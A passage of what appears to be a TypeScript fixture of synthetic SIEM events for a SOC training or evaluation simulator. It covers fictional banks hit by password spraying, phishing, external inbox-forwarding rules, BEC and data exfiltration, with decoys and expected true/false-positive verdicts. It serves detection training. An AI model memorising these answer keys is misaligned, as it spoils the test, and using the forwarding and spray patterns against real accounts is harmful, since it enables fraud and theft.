    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "Okta recorded 52 password-guessing attempts targeting treasury team accounts",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "INVALID_CREDENTIALS",
           "okta.debugContext.debugData.riskLevel": "HIGH", "okta.client.geographicalContext.country": "Russia",
           "source.ip": "198.51.100.203",
           "action_result": "deny" }
  },
  {
    id: "qb_bf_02", ts: "2026-05-10T13:08:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "high",
    vendor: "Okta", src_ip: "198.51.100.203",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "Failures from 198.51.100.203 now target the SWIFT-Operators group; 3 MFA pushes were sent",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "MAX_RETRIES_EXCEEDED",
           "okta.debugContext.debugData.riskLevel": "HIGH",
           "source.ip": "198.51.100.203", "action_result": "deny" }
  },
  {
    id: "qb_bf_03", ts: "2026-05-10T13:10:00.000Z",
    source: "okta", event_type: "account_lockout", severity: "high",
    vendor: "Okta", src_ip: "198.51.100.203",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "Okta locked the f.zimmermann account after exceeding the failed-login threshold",
    raw: { "okta.eventType": "user.account.lock",
           "okta.target.alternateId": "f.zimmermann@quantumbank.ch", "okta.target.type": "User",
           "okta.outcome.result": "SUCCESS", "okta.outcome.reason": "LOCKED_OUT",
           "okta.client.ipAddress": "198.51.100.203", "action_result": "deny" }
  },
  {
    id: "qb_bf_04", ts: "2026-05-10T13:12:00.000Z",
    source: "proxy", event_type: "net_blocked", severity: "high",
    vendor: "Zscaler Internet Access", src_ip: "198.51.100.203",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "Zscaler blocked traffic from 198.51.100.203 to the SWIFT portal under the URL filtering policy",
    raw: { "zscaler.action": "Blocked", "zscaler.urlcategory": "Other Suspicious Destination",
           "zscaler.urlsupercategory": "Security",
           "zscaler.reason": "Blocked by URL Filtering policy",
           "zscaler.threatseverity": "Critical", "source.ip": "198.51.100.203",
           "source.geo.country_name": "Russia",
           "action_result": "blocked" }
  },

  // ── Bulk data copy - QuantumBank ─────────────────────────────────────────────
  {
    id: "qb_copy_01", ts: "2026-05-10T01:15:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "svc-backup@quantumbank.ch", src_ip: "10.100.1.5",
    hostname: "SRV-QB-BACKUP01",
    description: "svc-backup copied 18 GB from core-banking-prod to the DR vault - CyberArk-approved scheduled backup",
    raw: {
      "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "CopyObject",
      "aws.cloudtrail.awsRegion": "eu-central-2",
      "aws.cloudtrail.request_parameters.source_bucket": "core-banking-prod",
      "aws.cloudtrail.request_parameters.destination_bucket": "qb-dr-vault", "aws.cloudtrail.request_parameters.key": "ledger/nightly/ledger-snapshot.bak",
      "aws.cloudtrail.userIdentity.arn": "arn:aws:iam::208340629191:role/svc-backup",
      "aws.cloudtrail.additionalEventData.bytesTransferredOut": "19327352832",
      "action_result": "allowed" }
  },
  {
    id: "qb_copy_fp_01", ts: "2026-05-10T10:45:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "medium",
    // Was l.brunner on WKS-QB-020, the IT seat a story victim lands on: in that shift the decoy export read as the
    // incident. CloudTrail records no workstation, so the row names none.
    vendor: "AWS CloudTrail", user_email: "m.huber@quantumbank.ch", src_ip: "198.51.100.240",
    user_title: "Compliance Officer",
    description: "m.huber exported 12 GB PCI audit dataset from S3 - quarterly regulator submission",
    expected_verdict: "fp",
    fp_explanation: "CISO and Compliance approved this export for the quarterly FINMA and PCI-DSS audit submission (QB-COMPLIANCE-2026-Q2). m.huber is the Compliance Officer who files it, the bucket is the audit-reports bucket, and the session went through CyberArk. Standard quarterly process.",
    raw: {
      "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "GetObject",
      "aws.cloudtrail.awsRegion": "eu-central-2",
      "aws.cloudtrail.requestParameters.bucketName": "pci-audit-reports", "aws.cloudtrail.requestParameters.key": "regulator/2026-q2/pci-audit-dataset.zip",
      "aws.cloudtrail.userIdentity.userName": "m.huber",
      "aws.cloudtrail.additionalEventData.bytesTransferredOut": "12884901888",
      "action_result": "allowed" }
  },
  {
    id: "qb_copy_atk_01", ts: "2026-05-10T19:22:00.000Z",
    source: "edr", event_type: "edr_alert", severity: "high",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-033", user_email: "h.weber@quantumbank.ch",
    user_title: "Portfolio Manager",
    src_ip: "10.100.1.33",
    mitre_technique: "T1052.001", mitre_tactic: "Exfiltration",
    expected_verdict: "tp", is_detection: true,
    description: "Falcon Device Control policy 'PCI-USB-Block' blocked an unmanaged USB mass-storage device h.weber connected to WKS-QB-033 at 19:22 - the drive was denied all access before any file could be written. WKS-QB-033 is a workstation that handles SWIFT financial data.",
    raw: {
      "crowdstrike.event_simpleName": "DcUsbDeviceConnected", "crowdstrike.PatternDispositionDescription": "blocked",
      "crowdstrike.PolicyName": "PCI-USB-Block",
      "crowdstrike.DeviceManufacturer": "Verbatim", "crowdstrike.DeviceProduct": "STORE N GO",
      "crowdstrike.DeviceInstanceId": "USBSTOR\\Disk&Ven_Verbatim&Prod_STORE_N_GO&Rev_1.00\\9F2C1A44E8B70021&0", "crowdstrike.DeviceUsbClass": "8",
      "threat.technique.id": "T1052", "threat.technique.subtechnique.id": "T1052.001", "crowdstrike.SeverityName": "High",
      "action_result": "blocked" }
  },
  {
    id: "qb_copy_atk_02", ts: "2026-05-10T22:55:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "high",
    vendor: "AWS CloudTrail", user_email: "a.keller@quantumbank.ch", src_ip: "198.51.100.203",
    user_title: "Quantitative Analyst",
    mitre_technique: "T1530", mitre_tactic: "Collection",
    expected_verdict: "tp", is_detection: true,
    description: "a.keller synced 9.4 GB trading-positions S3 data to external AWS account at 22:55",
    raw: {
      "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "CopyObject",
      "aws.cloudtrail.awsRegion": "eu-central-2",
      "aws.cloudtrail.request_parameters.source_bucket": "trading-positions-live",
      "aws.cloudtrail.request_parameters.destination_bucket": "external-acct-991234-exfil", "aws.cloudtrail.request_parameters.key": "positions/live/positions-eod.csv",
      "aws.cloudtrail.userIdentity.userName": "a.keller",
      "aws.cloudtrail.sourceIPAddress": "198.51.100.203",
      "aws.cloudtrail.additionalEventData.bytesTransferredOut": "10091053875",
      "action_result": "allowed" }
  },

  // ── Email forwarding - QuantumBank (Okta / Zscaler) ──────────────────────────
  {
    id: "qb_fwd_01", ts: "2026-05-10T08:45:00.000Z",
    source: "o365", event_type: "account_modify", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "f.zimmermann@quantumbank.ch", src_ip: "10.100.1.55",
    user_title: "Equity Trader",
    description: "f.zimmermann created Outlook rule forwarding alerts to compliance-team@quantumbank.ch (IT confirmed)",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirms request INC-QB-3318: f.zimmermann asked to forward alerts to the compliance-team mailbox, a QuantumBank-owned shared mailbox.",
    raw: {
      "data.office365.Operation": "New-InboxRule", "data.office365.Workload": "Exchange",
      "data.office365.UserId": "f.zimmermann@quantumbank.ch",
      "data.office365.Parameters": "ForwardTo=compliance-team@quantumbank.ch; SubjectContainsWords=alert,violation,audit",
      "data.office365.ResultStatus": "Succeeded",
      "action_result": "allowed" }
  },
  {
    id: "qb_fwd_fp_01", ts: "2026-05-10T07:20:00.000Z",
    source: "o365", event_type: "account_modify", severity: "low",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "m.huber@quantumbank.ch", src_ip: "10.100.1.44",
    user_title: "Compliance Officer",
    description: "m.huber set O365 forwarding to m.huber.sabbatical@outlook.com - approved sabbatical leave",
    expected_verdict: "fp",
    fp_explanation: "HR and IT pre-approved this forwarding for m.huber's 6-month sabbatical (QB-HR-2026-S14). Standard sabbatical leave procedure at QuantumBank.",
    raw: {
      "data.office365.Operation": "Set-Mailbox", "data.office365.UserId": "m.huber@quantumbank.ch",
      "data.office365.Parameters": "ForwardingSmtpAddress=smtp:m.huber.sabbatical@outlook.com; DeliverToMailboxAndForward=true",
      "data.office365.ClientIP": "10.100.1.44", "data.office365.Workload": "Exchange",
      "action_result": "allowed" }
  },
  {
    id: "qb_fwd_atk_01", ts: "2026-05-10T23:39:00.000Z",
    source: "o365", event_type: "account_modify", severity: "critical",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "sec-canary.payments@quantumbank.ch", src_ip: "198.51.100.209",
    user_title: "Security canary mailbox",
    mitre_technique: "T1114.003", mitre_tactic: "Collection",
    expected_verdict: "fp", is_detection: true,
    description: "An inbox rule on the sec-canary.payments mailbox forwards SWIFT-keyword mail to an external protonmail.com address",
    fp_explanation: "Forwarding SWIFT and payment mail to an outside address is one of the most dangerous rules a bank mailbox can carry, so a critical alert is correct. The mailbox is sec-canary.payments, a security-owned canary seeded with synthetic payment notifications, and IT confirms ticket SEC-QB-2207: the quarterly red-team test of the BEC forwarding detection, approved by the CISO and run from the test vendor's address. Close it against the ticket; the same rule on a real payments mailbox would be a P1.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: ticket SEC-QB-2207, approved by the CISO, is the quarterly red-team test of the BEC forwarding detection. sec-canary.payments holds only synthetic payment notifications, qb-canary-sink@protonmail.com is the test vendor's collection mailbox, and 198.51.100.209 is the vendor's egress address in the test plan.",
    raw: {
      "data.office365.Operation": "New-InboxRule", "data.office365.UserId": "sec-canary.payments@quantumbank.ch",
      "data.office365.Parameters": "ForwardTo=qb-canary-sink@protonmail.com; SubjectContainsWords=SWIFT,transfer,payment,EUR",
      "data.office365.ClientIP": "198.51.100.209",
      "data.office365.ResultStatus": "Succeeded", "data.office365.Workload": "Exchange",
      "GeoLocation.country_name": "Switzerland",
      "action_result": "allowed" }
  },
];

// COMPANY_PROFILES (profile metadata) moved to companyProfilesMeta.ts - see the
// note at the top of this file. Import it from there for render-time use.

// ─────────────────────────────────────────────────────────────────────────────
// Attack event pools - 3 chains × 4 events per company
// Each chain escalates: medium → medium → high → critical
// Chains are 4 events each; attackChainLen=4 picks one full chain per injection
// ─────────────────────────────────────────────────────────────────────────────

// ── NexaCorp Financial Ltd. (MDE + Azure AD + O365 + Palo Alto) ──────────────
// Chain A: Phishing → O365 credential theft → inbox rule exfil
// Chain B: BEC - CEO account takeover → wire fraud instruction
// Chain C: Insider - departing trader bulk-downloads deal models
/**
 * A SIEM alert row (Microsoft Sentinel SecurityAlert shape) - the page an analyst actually gets:
 * entities and signals only, never the verdict or the lesson.
 */
/** The bank's internet-facing core-banking API (quantumbank-chain-c), as its nginx access log names it. */
const QB_COREBANK: WebSite = { site: "corebanking.quantumbank.ch", host: "web-corebank-01.quantumbank.ch", ip: "10.100.2.30", server: "nginx" };
const QB_C_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36";

function chainAlert(o: { id: string; ts: string; name: string; product: string; severity: "Medium" | "High"; mitre: string;
  user?: string; host?: string; ip?: string; props: Record<string, string>; description: string }): TelemetryEvent {
  const raw: Record<string, unknown> = { AlertName: o.name, ProductName: o.product, AlertSeverity: o.severity, Status: "New", TimeGenerated: o.ts, "event.action": "alert" };
  if (o.user) { const [n, d] = o.user.split("@"); raw["Entities.Account.Name"] = n; raw["Entities.Account.UPNSuffix"] = d; raw.CompromisedEntity = o.user; }
  if (o.host) raw["Entities.Host.HostName"] = o.host;
  if (o.ip) raw["Entities.IP.Address"] = o.ip;
  for (const [k, v] of Object.entries(o.props)) raw[`ExtendedProperties.${k}`] = v;
  return {
    id: o.id, ts: o.ts, source: "siem", vendor: "Microsoft Sentinel", event_type: "risk_score_change",
    severity: o.severity === "High" ? "high" : "medium", is_detection: true, mitre_technique: o.mitre,
    ...(o.user ? { user_email: o.user } : {}), ...(o.host ? { hostname: o.host } : {}), ...(o.ip ? { src_ip: o.ip } : {}),
    description: o.description, raw,
  } as TelemetryEvent;
}

const NEXACORP_ATTACKS: TelemetryEvent[] = [
  // ── Chain A ──────────────────────────────────────────────────────────────
  {
    id: "nx_a1", ts: "2026-05-10T09:05:00.000Z", source: "o365", event_type: "email_received",
    severity: "medium", vendor: "Microsoft 365 Unified Audit Log", user_email: "c.thornton@nexacorp.com",
    network: { domain: "nexacorp-secure-portal.com" },
    description: "Email from it-support@nexacorp-secure-portal.com delivered to c.thornton - DKIM and DMARC failed",
    mitre_technique: "T1566.002",
    raw: {
      "data.office365.Operation": "MessageDelivered",
      "data.office365.ResultStatus": "Delivered",
      "data.office365.SenderDomain": "nexacorp-secure-portal.com",
      "data.office365.ThreatTypes": "None",
      "email.from.address": "it-support@nexacorp-secure-portal.com",
      "email.to.address": "c.thornton@nexacorp.com",
      "email.subject": "ACTION REQUIRED: Reset your NexaCorp Portal credentials",
      "email.spf": "pass",
      "email.dkim": "fail",
      "email.dmarc": "fail",
      "action_result": "allowed" }
  },
  {
    id: "nx_a2", ts: "2026-05-10T09:21:00.000Z", source: "o365", event_type: "auth_success",
    severity: "medium", vendor: "Microsoft Entra ID", user_email: "c.thornton@nexacorp.com", src_ip: "198.51.100.211",
    description: "c.thornton signed in successfully from Amsterdam, Netherlands (198.51.100.211)",
    mitre_technique: "T1078",
    raw: {
      "data.office365.Operation": "UserLoggedIn",
      "data.office365.Workload": "AzureActiveDirectory",
      "data.office365.AzureActiveDirectoryEventType": "AccountLogon",
      "data.office365.UserId": "c.thornton@nexacorp.com",
      "data.office365.ActorIpAddress": "198.51.100.211",
      "data.office365.ClientIP": "198.51.100.211",
      "data.office365.ResultStatus": "Succeeded",
      "GeoLocation.country_name": "Netherlands",
      "GeoLocation.city_name": "Amsterdam",
      "GeoLocation.latitude": 52.3702,
      "GeoLocation.longitude": 4.8952,
      "action_result": "allowed" }
  },
  {
    id: "nx_a3", ts: "2026-05-10T09:25:00.000Z", source: "o365", event_type: "account_modify",
    severity: "high", vendor: "Microsoft 365 Unified Audit Log", user_email: "c.thornton@nexacorp.com",
    description: "c.thornton created inbox rule SyncRule01 auto-forwarding mail matching wire/transfer/payment keywords to an external address (d.rennik88@proton.me)",
    mitre_technique: "T1114.003",
    raw: { "data.office365.Operation": "New-InboxRule", "data.office365.Workload": "Exchange", "data.office365.RecordType": "1", "data.office365.Parameters": "[{\"Name\":\"ForwardTo\",\"Value\":\"d.rennik88@proton.me\"},{\"Name\":\"SubjectContainsWords\",\"Value\":\"wire,transfer,payment\"}]", "data.office365.ClientIP": "198.51.100.211", "action_result": "allowed" }
  },
  chainAlert({ id: "nx_a3b", ts: "2026-05-10T09:26:10.000Z", name: "Suspicious Email Forwarding Activity", product: "Microsoft Defender for Office 365", severity: "Medium", mitre: "T1114.003", user: "c.thornton@nexacorp.com", ip: "198.51.100.211", props: {"Rule Name": "SyncRule01", "Forwarding Address": "d.rennik88@proton.me", "Client IP Address": "198.51.100.211"}, description: "Sentinel received the Defender for Office 365 alert \"Suspicious Email Forwarding Activity\" (Medium) for c.thornton: rule SyncRule01 forwarding to d.rennik88@proton.me, client IP 198.51.100.211." }),
  {
    id: "nx_a4", ts: "2026-05-10T09:38:00.000Z", source: "cloud_azure", event_type: "cloud_api_call",
    severity: "critical", vendor: "Azure Monitor", user_email: "c.thornton@nexacorp.com", src_ip: "198.51.100.211",
    description: "c.thornton listed 12 secrets from kv-nexacorp-prod",
    mitre_technique: "T1552.001",
    raw: { "azure.activitylogs.operationName": "Microsoft.KeyVault/vaults/secrets/list", "azure.resource.name": "kv-nexacorp-prod", "azure.activitylogs.resultType": "Succeeded", "azure.activitylogs.identity.claims.ipaddr": "198.51.100.211", "action_result": "allowed" }
  },
  // ── Chain B ──────────────────────────────────────────────────────────────
  {
    id: "nx_b1", ts: "2026-05-10T10:00:00.000Z", source: "o365", event_type: "auth_success",
    severity: "medium", vendor: "Microsoft Entra ID", user_email: "ceo@nexacorp.com", src_ip: "198.51.100.213",
    description: "ceo@nexacorp.com signed in from 198.51.100.213 (Bucharest, RO) on a non-compliant device",
    mitre_technique: "T1078",
    raw: {
      "data.office365.Operation": "UserLoggedIn",
      "data.office365.Workload": "AzureActiveDirectory",
      "data.office365.AzureActiveDirectoryEventType": "AccountLogon",
      "data.office365.UserId": "ceo@nexacorp.com",
      "data.office365.ActorIpAddress": "198.51.100.213",
      "data.office365.ClientIP": "198.51.100.213",
      "data.office365.ResultStatus": "Succeeded",
      "data.office365.DeviceProperties.IsCompliant": "false",
      "GeoLocation.country_name": "Romania",
      "GeoLocation.city_name": "Bucharest",
      "GeoLocation.latitude": 44.4268,
      "GeoLocation.longitude": 26.1025,
      "action_result": "allowed" }
  },
  {
    id: "nx_b2", ts: "2026-05-10T10:08:00.000Z", source: "o365", event_type: "email_sent",
    severity: "medium", vendor: "Microsoft 365 Unified Audit Log", user_email: "ceo@nexacorp.com",
    description: "Email sent from ceo@nexacorp.com to finance@nexacorp.com requesting an immediate wire transfer",
    mitre_technique: "T1534",
    raw: {
      "data.office365.Operation": "SendMail",
      "data.office365.ClientIP": "198.51.100.213",
      "data.office365.MessageSizeBytes": "4210",
      "email.from.address": "ceo@nexacorp.com",
      "email.to.address": "finance@nexacorp.com",
      "email.subject": "URGENT: Wire transfer, please action immediately",
      "email.spf": "pass",
      "email.dkim": "pass",
      "email.dmarc": "pass",
      "action_result": "allowed" }
  },
  {
    id: "nx_b3", ts: "2026-05-10T10:15:00.000Z", source: "o365", event_type: "sharepoint_access",
    severity: "high", vendor: "Microsoft 365 Unified Audit Log", user_email: "ceo@nexacorp.com", src_ip: "198.51.100.213",
    description: "ceo@nexacorp.com accessed 23 files on SharePoint /sites/Finance and /sites/Legal",
    mitre_technique: "T1213",
    raw: { "data.office365.Operation": "FileAccessed", "data.office365.SiteUrl": "/sites/Finance/WireInstructions", "data.office365.ItemsAccessed": "23", "data.office365.ClientIP": "198.51.100.213", "action_result": "allowed" }
  },
  {
    id: "nx_b4", ts: "2026-05-10T10:22:00.000Z", source: "o365", event_type: "account_modify",
    severity: "critical", vendor: "Microsoft 365 Unified Audit Log", user_email: "ceo@nexacorp.com", src_ip: "198.51.100.213",
    description: "A hidden Outlook rule was created on ceo@nexacorp.com that forwards finance replies to an external address and moves them out of the inbox",
    mitre_technique: "T1114.003", mitre_tactic: "Collection",
    raw: {
      "data.office365.Operation": "New-InboxRule", "data.office365.UserId": "ceo@nexacorp.com",
      "data.office365.Parameters": "[{\"Name\":\"ForwardTo\",\"Value\":\"cfo.nexacorp@proton.me\"},{\"Name\":\"SubjectContainsWords\",\"Value\":\"wire,transfer,payment,invoice\"},{\"Name\":\"MoveToFolder\",\"Value\":\"RSS Subscriptions\"},{\"Name\":\"MarkAsRead\",\"Value\":\"true\"}]",
      "data.office365.ClientIP": "198.51.100.213",
      "GeoLocation.country_name": "Romania", "GeoLocation.city_name": "Bucharest",
      "data.office365.ResultStatus": "Succeeded", "data.office365.Workload": "Exchange",
      "action_result": "allowed" }
  },
  chainAlert({ id: "nx_b5", ts: "2026-05-10T10:23:00.000Z", name: "Suspicious inbox manipulation rule", product: "Microsoft Defender for Cloud Apps", severity: "High", mitre: "T1564.008", user: "ceo@nexacorp.com", ip: "198.51.100.213", props: {"Rule Actions": "Forward to external address; move to folder", "Client IP Address": "198.51.100.213"}, description: "Sentinel received the Defender for Cloud Apps alert \"Suspicious inbox manipulation rule\" (High) for ceo@nexacorp.com, client IP 198.51.100.213." }),
  // ── Chain C ──────────────────────────────────────────────────────────────
  {
    id: "nx_c1", ts: "2026-05-10T14:05:00.000Z", source: "o365", event_type: "sharepoint_access",
    severity: "medium", vendor: "Microsoft 365 Unified Audit Log", user_email: "m.edwards@nexacorp.com", src_ip: "10.20.1.55",
    description: "m.edwards downloaded 18 files from SharePoint /sites/Trading/DealModels",
    mitre_technique: "T1213",
    raw: { "data.office365.Operation": "FileDownloaded", "data.office365.SiteUrl": "/sites/Trading/DealModels", "data.office365.ItemsDownloaded": "18", "action_result": "allowed" }
  },
  {
    id: "nx_c2", ts: "2026-05-10T14:18:00.000Z", source: "edr", event_type: "file_create",
    severity: "medium", vendor: "Microsoft Defender for Endpoint", hostname: "LAPTOP-FIN-0417", src_ip: "10.20.1.55",
    description: "m.edwards copied 18 deal model files to USB E:\\ on LAPTOP-FIN-0417",
    mitre_technique: "T1052.001",
    file: { path: "E:\\DealModels\\DealModel_ProjectAlpha.xlsx", sha256: "fc5fe4cd910395903aa0fdc4cec74ee48c5e81c57f50182f76d778f3418e2c24" },
    raw: { "DeviceName": "laptop-nx-m.edwards", "DeviceId": "b91c4de2a7f0451c9d3e6f2a1b8c0d4e5f6a7b8c", "ActionType": "FileCreated", "FileName": "DealModel_ProjectAlpha.xlsx", "FolderPath": "E:\\DealModels\\DealModel_ProjectAlpha.xlsx", "SHA256": "fc5fe4cd910395903aa0fdc4cec74ee48c5e81c57f50182f76d778f3418e2c24", "InitiatingProcessFileName": "explorer.exe", "mde.AdditionalFields": "{\"DriveLetter\":\"E:\",\"SerialNumber\":\"4F3A-11B2\"}", "action_result": "allowed" }
  },
  {
    id: "nx_c3", ts: "2026-05-10T14:25:00.000Z", source: "edr", event_type: "net_connection",
    severity: "high", vendor: "Microsoft Defender for Endpoint", hostname: "LAPTOP-FIN-0417", src_ip: "10.20.1.55", dst_ip: "104.18.32.7", dst_port: 443,
    description: "22 MB outbound transfer from LAPTOP-FIN-0417 to transfernow.net (104.18.32.7:443) by chrome.exe",
    mitre_technique: "T1048",
    network: { domain: "transfernow.net", bytes_out: 23_068_672 },
    raw: { "DeviceName": "laptop-nx-m.edwards", "DeviceId": "b91c4de2a7f0451c9d3e6f2a1b8c0d4e5f6a7b8c", "ActionType": "ConnectionSuccess", "InitiatingProcessFileName": "chrome.exe", "RemoteIP": "104.18.32.7", "RemotePort": "443", "RemoteUrl": "transfernow.net", "mde.AlertTitle": "Outbound data transfer to a file-sharing service", "mde.IncidentId": "637000001111", "action_result": "allowed" }
  },
  {
    id: "nx_c4", ts: "2026-05-10T14:32:00.000Z", source: "o365", event_type: "email_sent",
    severity: "critical", vendor: "Microsoft 365 Unified Audit Log", user_email: "m.edwards@nexacorp.com",
    description: "m.edwards emailed DealModels_2026.zip (34 MB) to m.edwards.personal@gmail.com; DLP policy Confidential-NexaCorp matched in audit-only mode",
    mitre_technique: "T1048.003",
    raw: {
      "data.office365.Operation": "SendMail",
      "data.office365.RecipientAddress": "m.edwards.personal@gmail.com",
      "data.office365.AttachmentSizeBytes": "35651584",
      "data.office365.DlpPolicyMatch": "Confidential-NexaCorp",
      "data.office365.DlpAction": "AuditOnly",
      "email.from.address": "m.edwards@nexacorp.com",
      "email.to.address": "m.edwards.personal@gmail.com",
      "email.subject": "DealModels_2026 backup",
      "email.spf": "pass",
      "email.dkim": "pass",
      "email.dmarc": "pass",
      "action_result": "allowed" }
  },
  chainAlert({ id: "nx_c5", ts: "2026-05-10T14:33:00.000Z", name: "DLP policy match: Confidential-NexaCorp", product: "Microsoft Purview Data Loss Prevention", severity: "Medium", mitre: "T1048", user: "m.edwards@nexacorp.com", props: {"Policy Name": "Confidential-NexaCorp", "Policy Mode": "Audit", "Recipient": "m.edwards.personal@gmail.com", "Attachment": "DealModels_2026.zip"}, description: "Sentinel received the Purview DLP alert \"DLP policy match: Confidential-NexaCorp\" (Medium) for m.edwards: DealModels_2026.zip to m.edwards.personal@gmail.com, policy in audit mode." }),
  // ── Chain D: password spray against the internet-published Remote Desktop server (T1110.003) ──
  // SRV-NXC-RDS01 (10.10.20.31) is published on 198.51.100.161:3389 by the rule INBOUND-RDS01-RDP.
  // A client behind the Tor exit 185.220.101.45 sprays two passwords across nine domain accounts
  // over NLA (NTLM), then starts a third round. The second password is m.torres's real one. The
  // domain's lockout threshold is three: j.chen's third failure locks the account (4740 on the DC,
  // the PDC). Every failed attempt is a 4625 on the RDS host (type 3, NtLmSsp / NTLM, WorkstationName
  // = the client's own name, IpPort 0 as NLA logs it) and a 4776 on the DC that validated it; the
  // guess that worked is a 4624 type 3 there. The 4740 row carries the burst (18 failures and the one
  // success in 150 s) so the XDR workspace holds the whole spray however the feed re-times the rows.
  // PAN-OS sees the RDP connects: the brute-force signature 40021 ("MS-RDP Brute Force Attempt",
  // parent of the 33020 RDP connect signature, 8 connects in 100 s) fires in alert mode, so nothing
  // is blocked. Later the client opens a Remote Desktop session as m.torres (4624 type 10).
  {
    id: "nx_d1", ts: "2026-05-10T17:00:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "low", vendor: "Palo Alto Networks PAN-OS",
    hostname: "SRV-NXC-RDS01", src_ip: "185.220.101.45", dst_ip: "198.51.100.161", dst_port: 3389, protocol: "tcp", geo: { country: "Netherlands" },
    description: "PAN-OS allowed an RDP session from 185.220.101.45 to the published Remote Desktop server SRV-NXC-RDS01 (198.51.100.161:3389, translated to 10.10.20.31) under rule INBOUND-RDS01-RDP; the session closed after 1 second",
    mitre_technique: "T1133", mitre_tactic: "Initial Access",
    raw: { "pan.type": "TRAFFIC", "pan.subtype": "end", "pan.action": "allow", "pan.app": "ms-rdp", "pan.rule": "INBOUND-RDS01-RDP",
           "pan.natdst": "10.10.20.31", "pan.bytes_sent": "4381", "pan.bytes_received": "3127",
           "pan.elapsed_time": "1", "pan.session_end_reason": "tcp-fin",
           "source.ip": "185.220.101.45", "destination.port": "3389", "network.transport": "tcp",
           "action_result": "allowed" }
  },
  {
    id: "nx_d2", ts: "2026-05-10T17:00:51.000Z", source: "firewall", event_type: "ids_signature",
    severity: "high", vendor: "Palo Alto Networks PAN-OS",
    hostname: "SRV-NXC-RDS01", src_ip: "185.220.101.45", dst_ip: "198.51.100.161", dst_port: 3389, protocol: "tcp", geo: { country: "Netherlands" },
    description: "PAN-OS threat log: MS-RDP Brute Force Attempt (40021) from 185.220.101.45 to 198.51.100.161:3389 (SRV-NXC-RDS01), action alert: the session was not blocked",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    raw: { "pan.type": "THREAT", "pan.subtype": "vulnerability", "pan.threat_id": "40021", "pan.threat_name": "MS-RDP Brute Force Attempt",
           "pan.threat_category": "brute-force", "pan.severity": "high", "pan.action": "alert", "pan.app": "ms-rdp", "pan.rule": "INBOUND-RDS01-RDP",
           "pan.natdst": "10.10.20.31",
           "source.ip": "185.220.101.45", "destination.port": "3389", "network.transport": "tcp",
           "action_result": "allowed" }
  },
  {
    id: "nx_d3", ts: "2026-05-10T17:02:30.000Z", source: "ad", event_type: "account_lockout",
    severity: "high", vendor: "Windows Security",
    hostname: "SRV-NXC-DC01",
    description: "SRV-NXC-DC01 locked out j.chen; the caller computer is WIN-3VQ8KD2RLMP, the name the RDP client at 185.220.101.45 sent. In the 150 seconds before, that client made 19 network logon attempts on SRV-NXC-RDS01 against 9 accounts, two rounds of one password per account and then j.chen again: 18 failed (4625 there, 4776 Status 0xC000006A on the DC), and m.torres's second-round attempt succeeded (4624 type 3, 4776 Status 0x0). j.chen's third failure is the one that locked it",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    raw: { "event.code": "4740", "event.action": "account-locked-out",
           "winlog.channel": "Security", "winlog.computer_name": "SRV-NXC-DC01",
           "winlog.provider_name": "Microsoft-Windows-Security-Auditing",
           "winlog.event_data.TargetUserName": "j.chen",
           "winlog.event_data.CallerComputerName": "WIN-3VQ8KD2RLMP",
           "winlog.event_data.SubjectUserName": "SRV-NXC-DC01$",
           "winlog.event_data.SubjectUserSid": "S-1-5-18",
           "winlog.event_data.SubjectLogonId": "0x3e7",
           "host.name": "SRV-NXC-DC01", "action_result": "deny" },
    _burst: {
      host: "SRV-NXC-RDS01", dc: true, ip: "185.220.101.45", workstation: "WIN-3VQ8KD2RLMP",
      attempts: [
        // Round 1, one password per account.
        { at: -150.4, user: "j.chen@nexacorp.com" }, { at: -143.1, user: "r.avraham@nexacorp.com" }, { at: -135.9, user: "m.levi@nexacorp.com" },
        { at: -128.2, user: "d.cohen@nexacorp.com" }, { at: -121.0, user: "s.patel@nexacorp.com" }, { at: -113.6, user: "a.kaplan@nexacorp.com" },
        { at: -106.3, user: "l.ferreira@nexacorp.com" }, { at: -99.1, user: "t.harris@nexacorp.com" }, { at: -91.8, user: "m.torres@nexacorp.com" },
        // Round 2, the second password: m.torres's own.
        { at: -76.2, user: "j.chen@nexacorp.com" }, { at: -68.9, user: "r.avraham@nexacorp.com" }, { at: -61.5, user: "m.levi@nexacorp.com" },
        { at: -54.4, user: "d.cohen@nexacorp.com" }, { at: -47.0, user: "s.patel@nexacorp.com" }, { at: -39.8, user: "a.kaplan@nexacorp.com" },
        { at: -32.5, user: "l.ferreira@nexacorp.com" }, { at: -25.1, user: "t.harris@nexacorp.com" }, { at: -17.9, user: "m.torres@nexacorp.com", status: "0x0" },
        // Round 3 opens with j.chen: its third failure reaches the threshold (this 4740).
        { at: -0.4, user: "j.chen@nexacorp.com" },
      ],
    },
  } as TelemetryEvent,
  {
    id: "nx_d4", ts: "2026-05-10T17:06:40.000Z", source: "ad", event_type: "auth_failure",
    severity: "medium", vendor: "Windows Security",
    hostname: "SRV-NXC-RDS01", src_ip: "185.220.101.45",
